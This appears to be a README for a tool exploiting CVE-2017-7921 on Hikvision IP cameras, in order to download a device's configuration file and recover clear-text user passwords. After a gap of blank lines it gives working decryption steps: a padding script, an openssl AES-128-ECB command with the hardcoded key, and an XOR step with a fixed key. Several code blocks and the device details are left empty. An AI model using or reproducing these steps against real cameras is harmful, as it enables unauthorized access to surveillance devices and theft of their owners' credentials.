# hikvision_password_hack CVE-2017-7921
Exploits the CVE-2017-7921 vulnerability. Only works on semi-old firmwares like mine. On older firmwares you can use [hikvision-keygen](https://github.com/nnsee/hikvision-keygen)

## My device
- Model:
- Firmware version:

## ¿Your device is vulnerable?
Run on your browser search bar:
```
```
## How to run the script
On Linux or Windows (with WSL)
```
python3 hack.py <camera_ip>
```
For example:
```
python3 hack.py 192.168.0.14
```
Now you have a .bin file and has to be read with:
```

```
Here you can find all the configuration, including the clear-text passwords for all users ;)















python3 - <<'PY'
from pathlib import Path

data = Path("configurationFile").read_bytes()
padding = (-len(data)) % 16

data += b'\x00' * padding

Path("configurationFile.padded").write_bytes(data)

print(f"Tamaño original: {len(data) - padding}")
print(f"Bytes añadidos: {padding}")
print(f"Tamaño preparado: {len(data)}")
PY

openssl enc -d -aes-128-ecb \
-in configurationFile.padded \
-out aes_decrypted.bin \
-K 279977f62f6cfd2d91cd75b889ce0c9a \
-nopad -nosalt

python3 - <<'PY'
from pathlib import Path

data = Path("aes_decrypted.bin").read_bytes().rstrip(b'\x00')
key = bytes.fromhex("738B5544")

result = bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

Path("configuration_decrypted.bin").write_bytes(result)

print(f"Descifrado completado: {len(result)} bytes")
PY
